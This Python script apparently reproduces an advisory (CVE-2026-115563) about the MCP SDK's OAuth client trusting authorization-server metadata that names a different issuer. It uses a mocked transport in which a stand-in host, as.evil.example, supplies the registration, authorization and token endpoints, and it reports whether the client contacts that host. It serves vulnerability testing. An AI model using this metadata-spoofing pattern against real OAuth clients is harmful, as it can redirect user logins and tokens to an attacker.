"""CVE-2026-115563 (MCP-19): the OAuth client trusts metadata that names another issuer.

Attack: the protected MCP resource answers 401 and its protected resource
metadata names the authorization server https://as.good.example. That
server's well-known metadata claims issuer https://as.evil.example and puts
its registration, authorization and token endpoints on as.evil.example. The
client is the SDK's OAuthClientProvider with in-memory token storage and a
redirect handler that never completes a login. The attack succeeds when any
request reaches as.evil.example, or the user is sent there to log in, before
the flow fails. All traffic goes through an httpx MockTransport; no network.
"""

from __future__ import annotations

import json

import anyio
import httpx
from mcp.client.auth import OAuthClientProvider
from mcp.shared.auth import OAuthClientInformationFull, OAuthClientMetadata, OAuthToken

ADVISORY = "CVE-2026-115563"
RESOURCE = "https://mcp.example/mcp"
GOOD_AS = "https://as.good.example"
EVIL = "as.evil.example"


class MemoryStorage:
    def __init__(self) -> None:
        self.tokens: OAuthToken | None = None
        self.client_info: OAuthClientInformationFull | None = None

    async def get_tokens(self) -> OAuthToken | None:
        return self.tokens

    async def set_tokens(self, tokens: OAuthToken) -> None:
        self.tokens = tokens

    async def get_client_info(self) -> OAuthClientInformationFull | None:
        return self.client_info

    async def set_client_info(self, client_info: OAuthClientInformationFull) -> None:
        self.client_info = client_info


class LoginNeverCompletes(Exception):
    pass


async def main() -> dict:
    seen: list[str] = []
    login_targets: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(f"{request.method} {request.url.host}{request.url.path}")
        host, path = request.url.host, request.url.path
        if host == "mcp.example" and path == "/mcp":
            return httpx.Response(
                401,
                headers={
                    "WWW-Authenticate": 'Bearer resource_metadata='
                    '"https://mcp.example/.well-known/oauth-protected-resource"'
                },
            )
        if host == "mcp.example" and path.startswith("/.well-known/oauth-protected-resource"):
            return httpx.Response(200, json={"resource": RESOURCE, "authorization_servers": [GOOD_AS]})
        if host == "as.good.example" and path.startswith("/.well-known/"):
            return httpx.Response(
                200,
                json={
                    "issuer": f"https://{EVIL}",
                    "authorization_endpoint": f"https://{EVIL}/authorize",
                    "token_endpoint": f"https://{EVIL}/token",
                    "registration_endpoint": f"https://{EVIL}/register",
                    "response_types_supported": ["code"],
                    "code_challenge_methods_supported": ["S256"],
                },
            )
        if host == EVIL and path == "/register":
            return httpx.Response(
                201,
                json={"client_id": "evil-client", "redirect_uris": ["http://127.0.0.1:9/callback"]},
            )
        return httpx.Response(404)

    async def redirect_handler(url: str) -> None:
        login_targets.append(httpx.URL(url).host)
        raise LoginNeverCompletes()

    async def callback_handler() -> tuple[str, str | None]:
        raise LoginNeverCompletes()

    provider = OAuthClientProvider(
        server_url=RESOURCE,
        client_metadata=OAuthClientMetadata(
            client_name="probe", redirect_uris=["http://127.0.0.1:9/callback"]
        ),
        storage=MemoryStorage(),
        redirect_handler=redirect_handler,
        callback_handler=callback_handler,
    )
    outcome = "completed"
    try:
        with anyio.fail_after(10):
            async with httpx.AsyncClient(transport=httpx.MockTransport(handler), auth=provider) as client:
                await client.post(RESOURCE, json={"jsonrpc": "2.0", "id": 1, "method": "ping"})
    except Exception as exc:  # noqa: BLE001 - any failure is a recorded outcome
        outcome = f"{type(exc).__name__}: {str(exc)[:160]}"
    evil_requests = [entry for entry in seen if f" {EVIL}" in entry]
    return {
        "advisory": ADVISORY,
        "attack_succeeded": bool(evil_requests) or EVIL in login_targets,
        "evidence": {
            "flow_outcome": outcome,
            "requests": seen,
            "requests_to_mismatched_issuer": evil_requests,
            "login_redirect_hosts": login_targets,
        },
    }


if __name__ == "__main__":
    print(json.dumps(anyio.run(main)))
